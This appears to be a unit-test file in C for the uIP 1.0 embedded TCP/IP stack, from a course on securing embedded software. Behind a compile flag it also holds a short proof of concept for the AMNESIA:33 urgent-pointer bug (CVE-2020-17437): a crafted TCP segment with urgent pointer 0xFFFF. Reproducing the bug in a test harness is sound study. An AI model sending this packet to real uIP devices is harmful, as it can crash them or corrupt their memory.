/*
 * Minimal unit tests for uIP 1.0 (TDO4 - Securing Embedded Software).
 * Feeds hand-crafted IPv4 packets into uip_input() and checks the replies.
 * Built with --coverage so gcov/gcovr can report line and branch coverage
 * to SonarQube Cloud.
 *
 * Build with -DPOC_URGENT to also run a proof of concept of the
 * AMNESIA:33 TCP urgent pointer issue (CVE-2020-17437) under AddressSanitizer.
 */
#include <stdio.h>
#include <string.h>
#include "uip.h"
#include "uip_arp.h"
#include "uiplib.h"
#include "httpd.h"

typedef unsigned long u32_t;
/* Constants private to uip.c, copied here for the tests */
#define TCP_FIN 0x01
#define TCP_SYN 0x02
#define TCP_RST 0x04
#define TCP_PSH 0x08
#define TCP_ACK 0x10
#define TCP_URG 0x20
#define ICMP_ECHO_REPLY 0
#define ICMP_ECHO       8

#define IPBUF ((struct uip_tcpip_hdr *)&uip_buf[UIP_LLH_LEN])
#define ICMPBUF ((struct uip_icmpip_hdr *)&uip_buf[UIP_LLH_LEN])

static int failures = 0;
#define CHECK(cond, name) do { \
    if (cond) { printf("[PASS] %s\n", name); } \
    else { printf("[FAIL] %s\n", name); failures++; } } while (0)

void uip_log(char *m) { printf("uIP log: %s\n", m); }

static void fill_ip(u8_t proto, u16_t total_len)
{
  memset(&uip_buf[UIP_LLH_LEN], 0, UIP_BUFSIZE - UIP_LLH_LEN);
  IPBUF->vhl = 0x45;
  IPBUF->len[0] = total_len >> 8;
  IPBUF->len[1] = total_len & 0xff;
  IPBUF->ttl = 64;
  IPBUF->proto = proto;
  uip_ipaddr(IPBUF->srcipaddr, 192, 168, 0, 1);
  uip_ipaddr(IPBUF->destipaddr, 192, 168, 0, 2);
  IPBUF->ipchksum = 0;
  IPBUF->ipchksum = ~(uip_ipchksum());
  uip_len = total_len;
}

static void put32(u8_t *p, u32_t v)
{
  p[0] = v >> 24; p[1] = v >> 16; p[2] = v >> 8; p[3] = v;
}

static u32_t get32(const u8_t *p)
{
  return ((u32_t)p[0] << 24) | ((u32_t)p[1] << 16) | ((u32_t)p[2] << 8) | p[3];
}

static void send_tcp(u16_t port, u8_t flags, u32_t seq, u32_t ack, const char *data,
                     u16_t datalen, u16_t urgp)
{
  u16_t total = UIP_IPTCPH_LEN + datalen;
  fill_ip(UIP_PROTO_TCP, total);
  IPBUF->srcport = HTONS(40000);
  IPBUF->destport = HTONS(port);
  put32(IPBUF->seqno, seq);
  put32(IPBUF->ackno, ack);
  IPBUF->tcpoffset = 5 << 4;
  IPBUF->flags = flags;
  IPBUF->wnd[0] = 0x10;
  IPBUF->urgp[0] = urgp >> 8;
  IPBUF->urgp[1] = urgp & 0xff;
  if (datalen > 0) {
    memcpy(&uip_buf[UIP_LLH_LEN + UIP_IPTCPH_LEN], data, datalen);
  }
  IPBUF->tcpchksum = 0;
  IPBUF->tcpchksum = ~(uip_tcpchksum());
  uip_input();
}

static void test_uiplib(void)
{
  u8_t addr[4];
  CHECK(uiplib_ipaddrconv("192.168.1.42", addr) == 1 &&
        addr[0] == 192 && addr[1] == 168 && addr[2] == 1 && addr[3] == 42,
        "uiplib: valid dotted IP is parsed");
  CHECK(uiplib_ipaddrconv("10.0.0.256", addr) == 0,
        "uiplib: octet > 255 is rejected");
  CHECK(uiplib_ipaddrconv("abc", addr) == 0,
        "uiplib: non numeric string is rejected");
}

static void test_bad_ip_header(void)
{
  fill_ip(UIP_PROTO_ICMP, 28);
  IPBUF->vhl = 0x46; /* IP options are not supported by uIP */
  uip_input();
  CHECK(uip_len == 0, "ip: packet with wrong version/header length is dropped");

  fill_ip(UIP_PROTO_ICMP, 28);
  IPBUF->ipchksum ^= 0x1234; /* corrupt the checksum */
  uip_input();
  CHECK(uip_len == 0, "ip: packet with bad checksum is dropped");
}

static void test_icmp_echo(void)
{
  fill_ip(UIP_PROTO_ICMP, 28);
  ICMPBUF->type = ICMP_ECHO;
  ICMPBUF->icmpchksum = 0;
  ICMPBUF->icmpchksum = ~(uip_chksum((u16_t *)&ICMPBUF->type, 8));
  uip_input();
  CHECK(uip_len > 0 && ICMPBUF->type == ICMP_ECHO_REPLY,
        "icmp: echo request gets an echo reply");
}

static void test_tcp(void)
{
  u32_t server_seq;

  /* SYN on a closed port must be answered with RST */
  send_tcp(81, TCP_SYN, 1000, 0, NULL, 0, 0);
  CHECK(uip_len > 0 && (IPBUF->flags & TCP_RST) != 0,
        "tcp: SYN on a closed port gets a RST");

  /* SYN on port 80 (httpd listens there) must get a SYN-ACK */
  send_tcp(80, TCP_SYN, 1000, 0, NULL, 0, 0);
  CHECK(uip_len > 0 && (IPBUF->flags & (TCP_SYN | TCP_ACK)) == (TCP_SYN | TCP_ACK),
        "tcp: SYN on listening port gets a SYN-ACK");
  server_seq = get32(IPBUF->seqno);

  /* Final ACK of the three way handshake */
  send_tcp(80, TCP_ACK, 1001, server_seq + 1, NULL, 0, 0);
  CHECK(uip_conns[0].tcpstateflags == UIP_ESTABLISHED,
        "tcp: connection is ESTABLISHED after handshake");

#ifdef POC_URGENT
  /* AMNESIA:33 / CVE-2020-17437: urgent pointer is not validated.
     10 bytes of data but urgent pointer = 0xFFFF -> uip_len underflows and
     uip_appdata points 65535 bytes past the receive buffer. */
  printf("PoC: sending 10 bytes of data with urgent pointer 0xFFFF...\n");
  send_tcp(80, TCP_ACK | TCP_PSH | TCP_URG, 1001, server_seq + 1, "GET / HTTP", 10, 0xFFFF);
  printf("PoC: still alive, uip_len = %u\n", uip_len);
#else
  send_tcp(80, TCP_ACK | TCP_PSH, 1001, server_seq + 1, "GET / HTTP/1.0\r\n\r\n", 18, 0);
  CHECK(uip_len > 0, "tcp: HTTP request gets an answer from httpd");

  send_tcp(80, TCP_RST, 1019, server_seq + 1, NULL, 0, 0);
  CHECK(uip_conns[0].tcpstateflags == UIP_CLOSED,
        "tcp: RST closes the connection");
#endif
}

int main(void)
{
  uip_ipaddr_t ip;
  setvbuf(stdout, NULL, _IONBF, 0); /* unbuffered: keep output even if uIP crashes */
  uip_init();
  uip_arp_init();
  uip_ipaddr(ip, 192, 168, 0, 2);
  uip_sethostaddr(ip);
  uip_ipaddr(ip, 255, 255, 255, 0);
  uip_setnetmask(ip);
  httpd_init();

  test_uiplib();
  test_bad_ip_header();
  test_icmp_echo();
  test_tcp();

  printf("\n%d test(s) failed\n", failures);
  return failures != 0;
}
